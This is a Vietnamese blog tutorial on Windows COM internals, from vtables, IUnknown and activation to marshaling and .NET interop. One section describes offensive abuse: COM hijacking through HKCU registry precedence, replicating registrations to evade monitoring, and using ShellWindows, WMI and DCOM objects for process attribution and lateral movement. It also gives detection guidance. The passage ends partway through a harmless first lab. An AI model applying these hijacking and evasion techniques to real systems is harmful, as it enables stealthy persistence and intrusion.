---
layout: blog
title: "COM - Component Object Model"
description: "Hiểu bản chất COM (Component Object Model) từ binary ABI, IUnknown, Class Factory, Activation, Marshaling đến COM Hijacking và Process Attribution trong Offensive Security."
date: 2026-12-17
author: Kaiversus
difficulty: Intermediate
---

## Overview

Windows cài sẵn hàng ngàn chức năng nằm rải rác trong các file DLL và EXE của hệ thống, được viết bởi nhiều tác giả và nhiều ngôn ngữ lập trình khác nhau. Để các chương trình (từ C++, C# đến Python) có thể gọi trực tiếp những tính năng này mà không phụ thuộc vào `compiler` hay ngôn ngữ nguồn, Microsoft tạo ra `COM (Component Object Model)` - một chuẩn [[ABI::Application Binary Interface: quy ước giao tiếp ở mức machine code (binary layout, calling convention), đảm bảo các module biên dịch từ những ngôn ngữ khác nhau vẫn gọi được hàm của nhau]] hoạt động độc lập với ngôn ngữ lập trình.

<img src="/assets/images/blogs/com/img_01.png" alt="img_01.png" style="width: 100%;">

Thay vì cho phép `client` chạm trực tiếp vào cấu trúc dữ liệu bên trong một đối tượng, COM đóng gói mỗi chức năng thành một `COM Object` và chỉ cung cấp quyền truy cập thông qua các `interface`. Mỗi `interface` thực chất là một con trỏ (`interface pointer`) trỏ tới `vtable` (`virtual method table`), trong đó 3 ô đầu tiên luôn cố định là `QueryInterface`, `AddRef` và `Release` của `IUnknown`. Miễn là `client` và `server` tuân thủ đúng bố cục `vtable` này ở mức nhị phân, chúng có thể tương tác với nhau bất kể ngôn ngữ triển khai.

Vì hệ thống có hàng ngàn `COM Object` và `interface` khác nhau, COM định danh từng loại bằng một mã [[GUID::Globally Unique Identifier: số nguyên 128-bit định danh duy nhất trên toàn hệ thống (dạng {XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}), giúp tránh xung đột tên giữa các CLSID, IID và AppId]] (ví dụ `{00021401-0000-0000-C000-000000000046}`): mỗi loại object có một [[CLSID::Class Identifier: mã GUID 128-bit định danh duy nhất một COM class trong Windows Registry (HKCR\CLSID)]], và mỗi `interface` có một [[IID::Interface Identifier: mã GUID 128-bit định danh duy nhất một interface, cố định hợp đồng các method và thứ tự ô trong vtable]].

Khi cần sử dụng một tính năng, `client` chỉ cần truyền `CLSID` và `IID` vào hàm [[CoCreateInstance::API của ole32.dll (CoCreateInstance(rclsid, pUnkOuter, dwClsContext, riid, ppv)) dùng để tra Registry theo CLSID, kích hoạt COM server và trả về interface pointer ứng với IID yêu cầu]] của **COM Runtime** (`ole32.dll`, chuyển tiếp xuống `combase.dll`). Từ đây, COM Runtime tự tra Registry tại `HKCR\CLSID\{GUID}` để tìm file thực thi tương ứng, khởi tạo object rồi trả về `interface pointer` cho `client`.

<img src="/assets/images/blogs/com/img_02.png" alt="img_02.png" style="width: 100%;">

Tùy vào cấu hình trong Registry, `COM Server` có thể chạy dưới dạng `in-process server` (nạp file DLL trực tiếp vào `client` process qua `subkey` `InprocServer32`) hoặc `out-of-process server` (khởi động file EXE ở một process tách biệt qua `subkey` `LocalServer32`). Dù nằm ở đâu, phía `client` vẫn gọi hàm qua `interface pointer` một cách đồng nhất, vì mọi cơ chế cross-process transport (nếu có) đều được COM tự động xử lý ở tầng dưới.

### Apartment (`STA` / `MTA`)

Vì nhiều `thread` có thể cùng muốn gọi vào một `COM Object`, COM đặt ra khái niệm **Apartment** (quy ước đồng bộ hóa `thread`) ngay khi gọi `CoInitializeEx(nullptr, dwCoInit)` để quyết định `thread` nào được phép thực thi method trên object và lời gọi đó **chạy ngay** hay **phải xếp hàng**.

- **STA (Single-Threaded Apartment,** `COINIT_APARTMENTTHREADED`**):** Thường dùng cho chương trình có UI. Mọi lời gọi vào object đều xếp hàng thông qua `message queue` của đúng một owner `thread` duy nhất và được xử lý tuần tự bên trong [[message loop::Vòng lặp GetMessage / DispatchMessage của một UI thread dùng để nhận và xử lý tuần tự các thông điệp Windows (WM_*), nơi STA xếp hàng các lời gọi COM]] ([[GetMessage / DispatchMessage::Cặp Win32 API lấy thông điệp từ message queue của thread và phân phối tới Window Procedure để xử lý tuần tự]]). Mọi lời gọi xuyên `apartment` đi vào `STA` bắt buộc phải `marshal` qua `message queue` này.
    
- **MTA (Multi-Threaded Apartment,** `COINIT_MULTITHREADED`**):** Thường dùng cho chương trình chạy nền không có UI. `Thread` gia nhập vào `thread pool` chung của `RPC runtime` và không cần `message loop`; nhiều `thread` có thể gọi vào object cùng lúc nên bản thân object phải tự đảm bảo `thread-safe`.
    

## COM Main Components

Bảng dưới đây tóm tắt vai trò của 5 thành phần chính tham gia vào một phiên làm việc COM:

| Component | Role | Action |
| --- | --- | --- |
| **Client** | Chương trình chủ động xin và điều khiển `COM Object` | Gọi `CoInitializeEx` để đăng ký `apartment`, gọi `CoCreateInstance` với `CLSID` và `IID`, giữ `interface pointer` rồi gọi `Release` khi xong việc. |
| **COM Runtime** | Bộ máy điều phối `activation`, `apartment` và `marshaling` | `ole32` tra Registry, nạp DLL hoặc nhờ `COM SCM` khởi động EXE, dựng `proxy`/`stub` khi cần và điều phối lời gọi xuyên ranh giới. |
| **Registry** | Ánh xạ `CLSID` sang file `server` trên đĩa | `HKCR\CLSID\{GUID}\InprocServer32` chứa đường dẫn DLL; `\LocalServer32` chứa đường dẫn EXE. |
| **COM Server** | DLL nằm trong `client` process hoặc EXE nằm ở process riêng, chứa code thật | `Server` giữ business logic, cung cấp `class factory` và dựng `vtable` cho từng `interface` mà object hỗ trợ. |
| **Proxy & Stub** | Cặp `marshal` / `unmarshal` cho lời gọi cross-process | `Proxy` nhận lời gọi ở phía `client`, `marshal` tham số gửi qua `RPC`/`LRPC`; `Stub` nhận và `unmarshal` ở phía `server`, gọi hàm thật rồi trả kết quả về. |

<img src="/assets/images/blogs/com/img_04.png" alt="img_04.png" style="width: 100%;">

## Anatomy of the Mechanism

### Object, Interface, and `IUnknown`

<img src="/assets/images/blogs/com/img_05.png" alt="img_05.png" style="width: 100%;">

Một `COM Object` không được cấp phát trực tiếp bằng toán tử `new` từ phía `client` mà được tạo thông qua [[IClassFactory::CreateInstance::Method của class factory dùng để cấp phát vùng nhớ cho COM Object trên heap, khởi tạo refCount = 1 và trả về interface pointer đầu tiên]]. Khi object được tạo, `reference count` (`refCount`) của nó được khởi tạo bằng `1` cho `interface pointer` đầu tiên sắp cấp.

Điểm quan trọng cần nhớ là thứ `client` nhận được không phải bản sao của object, mà là một `interface pointer` (`pInterface`) trỏ tới `vtable` sắp xếp theo đúng `IID` đã xin. Mọi lời gọi method sau đó đều đi theo đúng một đường: `pInterface → lpVtbl → Method()`.

Vì một object có thể hỗ trợ nhiều `interface` khác nhau, mọi `interface` đều phải kế thừa `IUnknown` với 3 method nền tảng nằm ở 3 ô đầu `vtable`:

- **[[QueryInterface::IUnknown::QueryInterface(riid, ppvObject): kiểm tra xem cùng COM Object hiện tại có hỗ trợ interface ứng với riid không; nếu có, trả về interface pointer mới và tự động gọi AddRef để tăng refCount]]**: Xin thêm một `interface` khác trên cùng object hiện tại.
    
- **[[AddRef::IUnknown::AddRef(): tăng reference count của object lên 1 mỗi khi có thêm một biến hoặc module giữ bản sao interface pointer]]**: Đăng ký thêm một quyền sở hữu.
    
- **[[Release::IUnknown::Release(): giảm reference count đi 1; ngay tại lần gọi đưa refCount về 0, destructor của object chạy tức thì và giải phóng vùng nhớ]]**: Trả lại quyền sở hữu khi dùng xong.
    

> **Lifecycle Flow Summary:** [[CoInitializeEx::CoInitializeEx(pvReserved, dwCoInit): khởi tạo COM library và đăng ký apartment (COINIT_APARTMENTTHREADED cho STA hoặc COINIT_MULTITHREADED cho MTA) cho thread hiện tại]] → `CoCreateInstance` (`refCount = 1`) → `QueryInterface` xin thêm `interface` (`refCount` tăng) → gọi method qua `vtable` → `Release` từng `interface pointer` sở hữu → [[CoUninitialize::CoUninitialize(): đóng COM library trên thread hiện tại và giải phóng toàn bộ tài nguyên COM runtime đã cấp phát ở CoInitializeEx]].

---

### Class Factory and Activation

<img src="/assets/images/blogs/com/img_06.png" alt="img_06.png" style="width: 100%;">

T*ại sao* `ole32.dll` *không tự gọi thẳng* `new MyObject()` *mà phải đi qua* ***Class Factory*** *(*`IClassFactory`*)?* Lý do nằm ở `binary ABI`: `ole32.dll` chỉ cầm một `CLSID` (con số 128-bit), hoàn toàn không biết kích thước vùng nhớ của object cần cấp phát hay `constructor` nằm ở địa chỉ nào bên trong file DLL/EXE của `COM Server`. Thay vì bắt mỗi DLL phải export hàng chục hàm `Create...()` riêng lẻ cho từng `CLSID`, COM quy ước mọi `COM Server` chỉ cần cung cấp một `interface` tạo object chuẩn hóa là `IClassFactory` (chứa 2 method chính sau `IUnknown`: `CreateInstance()` để gọi `new` cấp phát object thật trên heap và `LockServer()` để giữ DLL/EXE không bị unload khỏi RAM).

Khi `client` gọi `CoCreateInstance(rclsid, pUnkOuter, dwClsContext, riid, ppv)`, `ole32.dll` đọc khóa `HKCR\CLSID\{...}` trong Registry và thực hiện `activation` theo hai nhánh:

1. **In-process branch (**`InprocServer32`**):** Nếu object nằm trong một file DLL, `ole32` nạp trực tiếp DLL đó vào `client` process, rồi gọi hàm [[DllGetClassObject::Hàm export chuẩn của mọi COM DLL (DllGetClassObject(rclsid, riid, ppv)), nhận CLSID và trả về interface pointer tới IClassFactory để COM Runtime tạo object]] để lấy `interface pointer` của `IClassFactory` (`pFactory`). Sau đó `ole32` gọi `pFactory->CreateInstance(..., riid, ppv)` để chính mã nguồn bên trong DLL tự cấp phát object thật trên heap (đặt `refCount = 1`) và trả về `interface pointer` mục tiêu, rồi gọi `pFactory->Release()`. Vì chạy chung process, mọi lời gọi method sau đó nhảy thẳng vào `vtable` thật mà không cần `RPC`.
    
2. **Out-of-process branch (**`LocalServer32`**):** Nếu object nằm trong một file EXE riêng, `ole32` liên hệ với **COM Service Control Manager (SCM)** để khởi động EXE `server` (nếu chưa chạy). EXE `server` tự tạo `IClassFactory` của nó và đăng ký với hệ thống qua `CoRegisterClassObject`, rồi `ole32` nhận `interface pointer` của `IClassFactory` đó thông qua kênh `RPC`. Sau khi `CreateInstance` tạo object ở `server` process, `client` sẽ nhận về `interface pointer` trỏ tới `proxy` thay vì `vtable` trực tiếp.
    

> **Activation Flow Summary:** `CoInitializeEx` → `CoCreateInstance` (hoặc `CLSIDFromProgID` rồi `CoCreateInstance`) → `ole32` đọc `HKCR\CLSID` → **DLL branch**: nạp DLL & gọi `DllGetClassObject` / **EXE branch**: `SCM` kích hoạt & dựng `RPC` → `IClassFactory::CreateInstance` → trả về `interface pointer` với `refCount = 1`.

---

### Early Binding (`vtable`) vs Late Binding (`IDispatch`)

<img src="/assets/images/blogs/com/img_08.png" alt="img_08.png" style="width: 100%;">

Ở phần `IUnknown`, ta đã thấy mọi lời gọi COM trong C++ đều đi theo đường `pInterface → lpVtbl → Method()`. Tuy nhiên, để `compiler` C++ biết chính xác `SetPath` nằm ở ô số mấy trong `vtable` và nhận vào kiểu tham số gì, chương trình bắt buộc phải `#include` sẵn file header (`.h`) định nghĩa `IID` và `struct` của `interface` ngay từ lúc **compile-time**. Cách gọi nhảy thẳng vào offset cố định này gọi là **Early Binding**, cho tốc độ rất nhanh và không tốn chi phí tra cứu lúc chạy.

Vấn đề đặt ra là các `scripting language` như **PowerShell, VBScript hay JScript** không có bước biên dịch với file header C++. Vậy làm sao một dòng script ngắn ngủi như `$shell.ShellExecute(...)` vẫn gọi được COM object? Câu trả lời là **Late Binding** (hay **COM Automation**): thay vì nhảy thẳng vào `vtable` theo offset, mọi COM object hỗ trợ script đều triển khai chung một `interface` chuẩn là [[IDispatch::Interface chuẩn của COM Automation (kế thừa IUnknown) cho phép script gọi method/property động theo tên chuỗi tại runtime thông qua GetIDsOfNames và Invoke]].

Khi một script gọi hàm thông qua `IDispatch`, quá trình giải mã và thực thi diễn ra tại **runtime** qua 3 bước:

1. **Từ** `ProgID` **tìm ra** `CLSID`**:** Người viết script không cần nhớ chuỗi `GUID` 128-bit mà chỉ cần dùng tên ngắn (`ProgID`, ví dụ `"Shell.Application"`). Runtime gọi [[CLSIDFromProgID::Win32/COM API ánh xạ một chuỗi ProgID dễ đọc (ví dụ "Shell.Application") sang mã CLSID 128-bit tương ứng trong Registry]] để tra khóa `HKCR\Shell.Application\CLSID`, lấy `CLSID` thật rồi gọi `CoCreateInstance` xin `interface` `IDispatch`.
    
2. **Hỏi mã số của hàm (**`GetIDsOfNames`**):** Vì không biết `ShellExecute` nằm ở ô nào trong `vtable`, `client` gọi `IDispatch::GetIDsOfNames("ShellExecute")` để hỏi chính COM object: *"Hàm tên* `ShellExecute` *bên trong bạn có mã số (*`DISPID`*) là bao nhiêu?"*.
    
3. **Đóng gói tham số và gọi gián tiếp (**`Invoke`**):** Sau khi nhận được con số `DISPID`, `client` gói các tham số truyền vào thành mảng `VARIANT` (`DISPPARAMS`) rồi gọi `IDispatch::Invoke(DISPID, ...)`. Lúc này COM object tự tra `DISPID` để nhảy vào hàm thật bên trong.
    

> **Offensive Perspective:** Các initial-access script (VBScript/JScript) rất ưa chuộng `Late Binding` vì chỉ cần gọi thẳng theo `ProgID` và tên hàm bằng chuỗi text (`WScript.Shell`, `ADODB.Stream`, `Shell.Application`) mà không cần định nghĩa `struct` hay `vtable`. Tuy nhiên, chính vì tên hàm và tham số đi qua `GetIDsOfNames` / `Invoke` ở dạng chuỗi tại runtime nên các giải pháp như `AMSI` rất dễ bắt được nếu script không được obfuscate.

---

### COM & .NET Interop (`RCW`, `CCW`, and Surrogate)

<img src="/assets/images/blogs/com/img_09.png" alt="img_09.png" style="width: 100%;">

COM ra đời cho thế giới **Native C/C++** (unmanaged `memory model`: tự quản lý vòng đời bằng `AddRef`/`Release`, làm việc với raw pointer và trả lỗi qua `HRESULT`). Trong khi đó, `.NET` **(C#, PowerShell)** chạy bên trong [[CLR::Common Language Runtime: môi trường thực thi ảo của .NET chịu trách nhiệm JIT-compile mã IL thành machine code, quản lý bộ nhớ (Garbage Collector), AppDomain và COM Interop]] (managed `memory model`: có `Garbage Collector` tự thu gom rác, quản lý kiểu `System.String` và ném `Exception`). Vì hai thế giới này có mô hình bộ nhớ hoàn toàn khác nhau, `CLR` phải dựng lên các lớp bọc trung gian để phiên dịch qua lại:

1. **Từ .NET gọi xuống Native COM (**`RCW`**: Runtime Callable Wrapper):** Khi bạn chạy `New-Object -ComObject ...` trong PowerShell hoặc gọi COM từ C#, `CLR` không đưa thẳng `interface pointer` cho code managed mà tạo ra một object trung gian gọi là **RCW** bọc bên ngoài. Phía .NET nhìn `RCW` như một object C# bình thường, còn bên dưới `RCW` tự chuyển đổi kiểu dữ liệu và âm thầm gọi `AddRef`/`Release` lên COM object thật. Điểm cần lưu ý là `RCW` chỉ gọi `Release()` khi `Garbage Collector` (`GC`) của .NET chạy dọn rác, khiến COM object có thể bị giữ sống lâu hơn dự kiến. Do đó, trong các kịch bản cần giải phóng tài nguyên ngay lập tức (như Lab 2 bên dưới), ta phải gọi [[Marshal::ReleaseComObject::API của .NET System.Runtime.InteropServices.Marshal dùng để giảm reference count của Runtime Callable Wrapper (RCW) và ép giải phóng COM proxy ngay lập tức thay vì chờ Garbage Collector]] để trả quyền sở hữu ngay.
    
2. **Từ Native C/C++ gọi ngược vào .NET (**`CCW`**: COM Callable Wrapper):** Ngược lại, nếu bạn viết một DLL bằng C# (`.NET assembly`) nhưng muốn một chương trình C/C++ gọi nó qua `CoCreateInstance` như một COM object bình thường, bạn đánh dấu class C# bằng `[ComVisible(true)]` và `[Guid("...")]`. Lúc này, trong Registry khóa `InprocServer32` không trỏ thẳng vào file `.NET` DLL (vì native `LoadLibrary` không tự chạy được [[IL::Intermediate Language (MSIL/CIL): mã trung gian độc lập kiến trúc CPU do compiler .NET (C#, VB.NET) biên dịch ra trước khi CLR JIT-compile thành machine code]] của .NET), mà trỏ tới `mscoree.dll` (engine khởi động `CLR` của Windows). Để `mscoree.dll` biết chính xác phải nạp file `.NET assembly` nào từ ổ đĩa, khóa `InprocServer32` cần khai báo thêm các giá trị định danh:
    
    - `Assembly` & `Class`: Tên assembly và tên đầy đủ của class `.NET` cần khởi tạo.
        
    - `CodeBase` (`file:///C:\...\file.dll`): Đường dẫn trực tiếp tới file `.NET assembly` nằm ở thư mục bất kỳ (không cần cài vào [[GAC::Global Assembly Cache: kho lưu trữ tập trung của Windows (C:\Windows\Microsoft.NET\assembly) dành cho các .NET assembly dùng chung toàn hệ thống]]).
        
    - `RuntimeVersion` (`v4.0.30319`): Khóa cứng phiên bản `CLR` (.NET Framework 4.x) sẽ được khởi tạo.
        
    - `ThreadingModel = Both`: Cho phép object chạy trực tiếp trên cả `STA` lẫn `MTA` `thread` mà không tốn chi phí `marshaling`.
        
    
    Khi native `client` gọi `CoCreateInstance`, `ole32.dll` nạp `mscoree.dll`, khởi tạo `CLR` + [[AppDomain::Application Domain: đơn vị cô lập logic bên trong một .NET process, cho phép nạp, chạy và tách biệt nhiều .NET assembly trong cùng một process]] theo đúng `RuntimeVersion` để tải `.NET assembly` từ `CodeBase`, rồi sinh ra **CCW**. Lớp `CCW` này dựng sẵn một `vtable` chuẩn COM cho phía C/C++ gọi vào; khi nhận lời gọi, `CCW` dịch tham số từ native sang managed rồi chuyển tiếp vào method C# tương ứng.
    
3. **Tách process bằng COM Surrogate (**`dllhost.exe` **+** `AppId`**):** Nếu chỉ cấu hình `InprocServer32 -> mscoree.dll`, toàn bộ `CLR` sẽ bị nạp trực tiếp vào `client` process (ví dụ một process C++ thuần túy bỗng nhiên tải `clr.dll`, rất dễ gây chú ý). Để tránh điều này, Registry COM cho phép gắn thêm khóa `AppId` (`DllSurrogate`). Khi thấy `AppId`, `ole32.dll` không nạp `mscoree.dll` vào `client` nữa mà nhờ `SCM` khởi chạy [[COM Surrogate::Process trung gian hợp pháp của Windows (dllhost.exe) được cấu hình qua AppId/DllSurrogate để làm host chạy thay cho các in-process DLL hoặc .NET assembly]]. Toàn bộ `CLR`, `CCW` và `.NET assembly` sẽ chạy cô lập bên trong `dllhost.exe`, còn `client` native chỉ giao tiếp với `dllhost.exe` qua `proxy`/`stub` (`LRPC`).
    

---

### Marshaling, RPC, and Proxy/Stub

Khi `client` và `server` không nằm chung `address space` (như `out-of-process server` ở `LocalServer32`), hoặc khi lời gọi đi xuyên qua ranh giới `apartment` (ví dụ từ `MTA` gọi sang `STA`), `client` không thể nhảy trực tiếp vào `vtable` của object thật.

Thay vào đó, COM dựng lên một cặp [[proxy::Object "đóng thế" nằm bên trong client process, mang cùng vtable với interface thật để nhận lời gọi và marshal tham số gửi đi]] ở phía `client` và [[stub::Thành phần nằm bên trong server process, nhận gói byte NDR, unmarshal thành tham số đúng kiểu, rồi mới gọi vào hàm thật]] ở phía `server`. Khi `client` gọi method trên `proxy`, tham số sẽ được [[marshal::Quá trình serialize tham số thành chuỗi byte theo chuẩn NDR để gửi qua ranh giới process hoặc apartment, rồi deserialize (unmarshal) ở đầu bên kia]] thành chuỗi byte theo chuẩn [[NDR::Network Data Representation: chuẩn định dạng nhị phân của RPC/COM dùng để serialize các kiểu dữ liệu (số nguyên, chuỗi kèm độ dài, mảng, interface pointer) thành luồng byte khi marshaling]], rồi vận chuyển qua kênh [[LRPC::Local RPC (ALPC): cơ chế giao tiếp liên process (IPC) tối ưu trên cùng một máy Windows, dùng kernel làm trung gian vận chuyển gói byte giữa proxy và stub]] (hoặc [[RPC::Remote Procedure Call: giao thức cho phép một process gọi hàm thực thi bên trong một process khác (cùng máy hoặc qua mạng) như gọi hàm cục bộ]]) để `stub` `unmarshal`, gọi hàm thật rồi `marshal` kết quả cùng `HRESULT` trả về cho `client`.

<img src="/assets/images/blogs/com/img_06_1.png" alt="img_06_1.png" style="width: 100%;">

Quá trình một lời gọi đi qua ranh giới process diễn ra theo 6 bước tuần tự từ `client` sang `server` rồi quay ngược lại:

1. **Gọi qua** `proxy`**:** `Client` viết code gọi hàm như bình thường, nhưng thứ đứng sau `vtable` ở phía `client` là `proxy` chứ không phải object thật.
    
2. **Đóng gói (**`marshal`**):** `Proxy` duyệt từng tham số theo mô tả kiểu và chép vào gói `NDR` (số nguyên chép nguyên vẹn, chuỗi kèm độ dài, mảng kèm số phần tử), nên chi phí xử lý tỉ lệ thuận với dung lượng dữ liệu.
    
3. **Vận chuyển (**`LRPC`**):** Gói dữ liệu đi qua kênh `LRPC` nội bộ tới `server` process đã đăng ký `RPC` endpoint.
    
4. **Mở gói (**`unmarshal`**):** `Stub` cấp phát vùng nhớ trong `server` process, dựng lại đúng hình dạng tham số rồi mới gọi vào hàm thật.
    
5. **Thực thi thật:** Logic chạy ngay trong `server` process với quyền hạn và `context` của `server`. Đây chính là điểm mà `operator` có thể mượn process đích để thực thi tác vụ thay mình.
    
6. **Chiều về:** Kết quả và mã `HRESULT` được `stub` `marshal` ngược về `proxy`; nếu hàm thật thất bại, `client` nhận đúng mã lỗi đó ngay tại dòng gọi ban đầu.
    

> **Marshaling Flow Summary:** `Client` gọi `proxy` → `marshal` `NDR` → `LRPC`/`RPC` → `stub` `unmarshal` → hàm thật chạy trong `server` process (trên `thread` theo `apartment`) → `marshal` kết quả và `HRESULT` về `client`.

---

### Operator Abuse (COM Hijacking & Process Attribution)

<img src="/assets/images/blogs/com/img_07.png" alt="img_07.png" style="width: 100%;">

Trong Windows, `HKCR` (`HKEY_CLASSES_ROOT`) không phải là một `Registry hive` độc lập mà là `merged view` (gộp chung) giữa cấu hình toàn máy (`HKLM\Software\Classes`) và cấu hình của người dùng hiện tại (`HKCU\Software\Classes`). Khi tra cứu một `CLSID`, **nhánh** `HKCU` **luôn được ưu tiên đọc trước** `HKLM` (một thiết kế có chủ đích để mỗi tài khoản có thể tự tùy biến COM).

`Operator` lợi dụng cơ chế này theo 3 hướng chính mà không cần quyền Administrator:

1. **In-Process COM Hijacking (**`HKCU` **/** `TreatAs`**):** Khi `ole32.dll` tra `HKCR\CLSID\{GUID}`, nó đọc khóa ghi đè nằm trong `HKCU\Software\Classes\CLSID\{GUID}\InprocServer32` trước khóa gốc ở `HKLM`, rồi nạp thẳng DLL của `operator` vào `client` process với toàn bộ quyền của process đó. Để chương trình gốc không bị crash ngay lần gọi đầu, DLL giả mạo bắt buộc phải export hàm `DllGetClassObject` đúng chuẩn và `forward` các lời gọi `interface` sang object gốc thật (`COM Proxying`).
    
2. **COM Registration Replication (**`HKCU`**):** Thay vì trỏ `InprocServer32` sang DLL giả, `operator` sao chép nguyên vẹn khóa đăng ký của một COM object hợp pháp (ví dụ [[ADODB.Stream::COM object chuẩn của Windows (msado15.dll) dùng để đọc, ghi và thao tác luồng dữ liệu nhị phân hoặc text trong bộ nhớ và ra file trên đĩa]]) từ `HKLM` sang `HKCU`. Nhờ thứ tự ưu tiên của `HKCR`, mọi lời gọi kích hoạt object đó sau này sẽ đọc cấu hình từ `HKCU` thay vì `HKLM`, giúp né các rule giám sát chỉ theo dõi truy vấn COM nhạy cảm trên nhánh `HKLM`.
    
3. **Out-of-Process COM Abuse (Process Attribution):** Thay vì tự gọi Win32 API nhạy cảm (`CreateDirectoryW`, `CreateFileW`, `RegSetValueExW`) từ `process` của mình, `operator` kích hoạt các COM object hợp pháp có sẵn của Windows để ủy quyền thực thi sang system process:
    
    - `CLSID_ShellWindows` (`Shell.Application`): Nhờ `explorer.exe` thực hiện thao tác tạo thư mục hoặc chạy `child process` thông qua `LRPC`.
        
    - `CLSID_WbemLocator` (`StdRegProv`): Nhờ `wmiprvse.exe` đọc/ghi khóa Registry ở `context` 64-bit.
        
    - `MMC20.Application` / `ShellBrowserWindow`: Kích hoạt lệnh từ xa hoặc vượt ranh giới quyền thông qua [[DCOM::Distributed COM: mở rộng của COM cho phép kích hoạt và gọi method trên COM object nằm ở một máy tính khác trong mạng thông qua RPC]] / `RPC`.
        

> **Detection Surface:** Dù COM giúp làm mờ nguồn gốc hành vi, mọi kỹ thuật lạm dụng đều để lại dấu vết ở tầng Registry và Runtime:
> 
> - **Registry telemetry:** Theo dõi thao tác tạo/sửa mới dưới `HKCU\Software\Classes\CLSID` (đặc biệt là `InprocServer32`, `LocalServer32`, `TreatAs`) trỏ tới đường dẫn người dùng có quyền ghi (user-writable path).
>     
> - **Image load:** Cảnh báo khi một signed system process hoặc ứng dụng hợp pháp nạp DLL không có chữ ký số từ các thư mục bất thường (`%LOCALAPPDATA%`, `%APPDATA%`, `C:\ProgramData`).
>     
> - **Surrogate & RPC anomalies:** Giám sát `dllhost.exe` hoặc `explorer.exe` thực hiện hành vi bất thường (tạo file thực thi, tải `.NET assembly` lạ, kết nối mạng) ngay sau khi có thay đổi Registry COM.
>     

---

### COM Objects & APIs Reference

Tổng hợp nhanh toàn bộ các **COM Object / Interface** và **Win32/COM API** xuất hiện trong bài trước khi bước vào phần thực hành:

**1\. COM Objects & Interfaces:**

| Name | Type / Identifier | Vai trò trong hệ thống & bài viết |
| --- | --- | --- |
| `IUnknown` | Base `Interface` | Interface gốc của mọi COM interface, chứa 3 hàm: `QueryInterface`, `AddRef`, `Release`. |
| `IClassFactory` | Factory `Interface` | Chứa `CreateInstance()` để cấp phát `COM Object` trên heap theo đúng `CLSID`. |
| `IDispatch` | Automation `Interface` | Hỗ trợ `Late Binding` cho script qua `GetIDsOfNames()` và `Invoke()`. |
| `ShellLink` | `CLSID_ShellLink` (`shell32.dll`) | Tạo và chỉnh sửa file shortcut (`.lnk`) trên Windows (Lab 1 & Lab 3). |
| `IShellLinkW` | `Interface` (Unicode) | Thiết lập thuộc tính shortcut (`SetPath`, `SetArguments`, `SetDescription`, `SetShowCmd`). |
| `IPersistFile` | `Interface` | Lưu hoặc nạp dữ liệu của object ra file trên đĩa qua `Save()` (dùng chung với `ShellLink`). |
| `Shell.Application` | `ProgID` (`explorer.exe`) | Điều khiển Windows Shell qua `LocalServer32`, có method `ShellExecute()` chạy chương trình (Lab 2). |
| `CLSID_ShellWindows` | System `COM Object` | Truy cập danh sách cửa sổ Explorer đang mở; thường bị lạm dụng để tạo folder/chạy lệnh qua `explorer.exe`. |
| `CLSID_WbemLocator` | WMI `COM Object` | Kết nối tới WMI (`StdRegProv`) để đọc/ghi Registry thông qua `wmiprvse.exe`. |
| `ADODB.Stream` | `ProgID` (`msado15.dll`) | Đọc/ghi luồng dữ liệu binary/text trong RAM hoặc ra file; hay dùng trong VBScript và COM Replication. |
| `MMC20.Application` | `ProgID` (MMC) | Đối tượng quản trị của Microsoft Management Console, thường gặp trong `DCOM` lateral movement. |

**2\. Core Windows & COM APIs:**

| API | Thuộc thư viện / Layer | Chức năng chính |
| --- | --- | --- |
| `CoInitializeEx` / `CoUninitialize` | `ole32.dll` | Khởi tạo và đóng COM library cho `thread` hiện tại; chọn `STA` hoặc `MTA`. |
| `CoCreateInstance` | `ole32.dll` | Tra Registry theo `CLSID`, kích hoạt `server` (DLL/EXE) và trả về `interface pointer` đầu tiên. |
| `DllGetClassObject` | COM DLL (`Server`) | Hàm export của COM DLL trả về `IClassFactory` cho `ole32.dll`. |
| `CLSIDFromProgID` | `ole32.dll` | Chuyển `ProgID` dạng chuỗi (ví dụ `"Shell.Application"`) thành `CLSID` 128-bit. |
| `QueryInterface` / `AddRef` / `Release` | `IUnknown` (`vtable[0..2]`) | Chuyển đổi `interface` trên cùng object và quản lý `refCount` vòng đời bộ nhớ. |
| `GetIDsOfNames` / `Invoke` | `IDispatch` | Tra `DISPID` theo tên hàm và thực thi method động tại runtime. |
| `Marshal::ReleaseComObject` | `.NET` (`mscorlib`) | Ép `RCW` giải phóng `COM proxy` và giảm `refCount` ngay lập tức thay vì chờ `GC`. |
| `GetMessage` / `DispatchMessage` | `user32.dll` | Cặp hàm chạy `message loop` của `STA` để xử lý tuần tự thông điệp và lời gọi COM. |
| `RegCreateKeyExW` / `RegSetValueExW` / `RegCloseKey` | `advapi32.dll` | Tạo/mở Registry key trong `HKCU`, ghi đường dẫn DLL + `ThreadingModel` và đóng handle (Lab 3). |

---

## Hands-on Lab: End-to-End COM Mechanics

Ba bài thực hành ngắn dưới đây liên kết toàn bộ kiến thức từ đầu bài: từ `Early Binding` + `vtable` + `IUnknown` (`Lab 1`), sang `Late Binding` + `Marshaling` + `RCW` (`Lab 2`), và cuối cùng là cài đặt `COM Hijacking` trong `HKCU` (`Lab 3`).

### Lab 1 (C++): `In-Process` Activation, `vtable`, `QueryInterface`, and `refCount`

Đoạn code dưới đây tạo `ShellLink` object (`shell32.dll`), dùng `IShellLinkW` cấu hình đường dẫn đích, sau đó dùng `QueryInterface` xin thêm `IPersistFile` trên cùng một object để lưu file `.lnk` xuống đĩa.

```cpp
#include <windows.h>
#include <objbase.h>
#include <shobjidl.h>
#include <stdio.h>

int main() {
    // 1. Khởi tạo COM library cho thread hiện tại theo mô hình STA (COINIT_APARTMENTTHREADED).
    //    Bắt buộc phải gọi trước bất kỳ hàm COM API nào khác trên thread này.
    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    if (FAILED(hr)) { printf("init failed 0x%08lX\n", hr); return 1; }

    // 2. Tạo COM Object theo CLSID_ShellLink và xin interface đầu tiên (IID_IShellLinkW).
    //    CLSCTX_INPROC_SERVER ép COM Runtime chỉ dùng nhánh DLL (shell32.dll), không qua RPC.
    //    Thành công: trả về interface pointer `link` trỏ tới vtable, refCount = 1.
    IShellLinkW* link = nullptr;
    hr = CoCreateInstance(CLSID_ShellLink, nullptr, CLSCTX_INPROC_SERVER,
                          IID_IShellLinkW, (void**)&link);
    if (FAILED(hr) || !link) { printf("create failed 0x%08lX\n", hr); CoUninitialize(); return 1; }

    // Early Binding: gọi các method của IShellLinkW nhảy thẳng vào vtable
    link->SetPath(L"C:\\Windows\\System32\\notepad.exe"); // Đường dẫn file thực thi đích
